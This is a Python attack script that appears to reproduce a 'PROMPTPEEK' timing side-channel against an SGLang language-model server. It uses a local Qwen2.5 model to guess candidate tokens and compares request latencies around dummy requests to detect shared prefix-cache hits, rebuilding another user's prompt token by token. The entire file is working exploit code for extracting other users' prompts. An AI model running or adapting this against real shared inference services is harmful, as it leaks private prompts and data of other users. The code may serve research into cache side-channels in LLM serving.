import asyncio
import time
import httpx
import torch
from transformers import AutoTokenizer, AutoModelForCausalLM

SERVER = "http://127.0.0.1:30000/generate"

# ----- Attacker parameters -----
DUMMY_TOKEN = "%"
PRE_DUMMY = 16     # must be > max_running_requests in sglang (you set it = 4)
POST_DUMMY = 16
TOP_K = 12         # number of candidate tokens tested per round

# Load same tokenizer + LLM as server
print("[*] Loading Qwen2.5 tokenizer + local model for candidate generation...")
tokenizer = AutoTokenizer.from_pretrained("Qwen/Qwen2.5-1.5B",
                                          trust_remote_code=True)
local_model = AutoModelForCausalLM.from_pretrained(
        "Qwen/Qwen2.5-1.5B",
        torch_dtype=torch.float16,
        device_map="auto",
        trust_remote_code=True
).eval()


def generate_candidates(prefix, k=TOP_K):
    """
    Use the same tokenizer + Qwen local model to get top-k next tokens.
    """
    inputs = tokenizer(prefix, return_tensors="pt").to(local_model.device)

    with torch.no_grad():
        outputs = local_model(**inputs)
    logits = outputs.logits[0, -1]      # last-token logits

    topk = torch.topk(logits, k)
    token_ids = topk.indices.tolist()

    # decode into actual tokens (including leading spaces!)
    tokens = [tokenizer.decode([tid]) for tid in token_ids]
    return tokens


async def send_req(client, text, tag):
    t0 = time.perf_counter()
    r = await client.post(
        SERVER,
        json={
            "text": text,
            "sampling_params": {
                "max_new_tokens": 1,
                "temperature": 0.0
            }
        },
        timeout=20.0,
    )
    t1 = time.perf_counter()
    return {
        "tag": tag,
        "text": text,
        "latency": t1 - t0,
        "resp": r.json()
    }


async def extract_next_token(prefix):
    """
    One token extraction round (PROMPTPEEK).
    Returns:
        predicted_token or None
    """

    candidates = generate_candidates(prefix)
    print("\n[*] Generated candidates:", candidates)

    async with httpx.AsyncClient() as client:
        tasks = []

        # ----- pre-dummy -----
        for i in range(PRE_DUMMY):
            tasks.append(send_req(client, prefix + DUMMY_TOKEN, f"pre_dummy_{i}"))

        # ----- candidates -----
        for c in candidates:
            tasks.append(send_req(client, prefix + c, f"cand_{c}"))

        # ----- post-dummy -----
        for i in range(POST_DUMMY):
            tasks.append(send_req(client, prefix + DUMMY_TOKEN, f"post_dummy_{i}"))

        results = await asyncio.gather(*tasks)

    # sort by arrival time
    results_sorted = sorted(results, key=lambda x: x["latency"])

    # detect match vs no-match
    dummy_idx = []
    cand_idx = []
    for idx, r in enumerate(results_sorted):
        if r["tag"].startswith("pre_dummy") or r["tag"].startswith("post_dummy"):
            dummy_idx.append(idx)
        elif r["tag"].startswith("cand_"):
            cand_idx.append(idx)

    min_cand = min(cand_idx)
    max_dummy = max(dummy_idx)
    has_match = min_cand < max_dummy

    print("\n[*] Match detection:")
    print("  min candidate index:", min_cand)
    print("  max dummy index:", max_dummy)
    print("  => Match detected?", has_match)

    # Print candidate ranking
    cand_results = [r for r in results_sorted if r["tag"].startswith("cand_")]
    print("\n[+] Candidate latencies:")
    for c in cand_results:
        print(f"  {c['tag']:<30} {c['latency']*1000:8.2f} ms")

    if not has_match:
        print("\n[!] No candidate inserted among dummy → NO MATCH → STOP THIS PROMPT.")
        return None

    # pick fastest candidate
    best = sorted(cand_results, key=lambda x: x["latency"])[0]
    predicted = best["tag"].replace("cand_", "")
    print(f"\n[✓] Predicted next token: {predicted}\n")

    return predicted


async def reconstruct_prompt(prefix):
    """
    Full prompt reconstruction loop
    """
    while True:
        print("\n============================================================")
        print("Current reconstructed prefix:", repr(prefix))

        next_tok = await extract_next_token(prefix)

        if next_tok is None:
            print("[!] No more matches → likely end of prompt / or missing candidates")
            break

        # append raw token (tokenizer includes any leading whitespace)
        prefix += next_tok

        # optional stopping rule: comma / period / newline etc
        if next_tok.strip() in [",", ".", "\n"]:
            print("[*] Punctuation detected, stopping.")
            break

    print("\n================ FINAL RECONSTRUCTED PROMPT ================")
    print(prefix)
    return prefix


if __name__ == "__main__":
    # seed prefix: usually attacker has recovered some prefix first
    seed = "Imagine you are an IT"
    asyncio.run(reconstruct_prompt(seed))
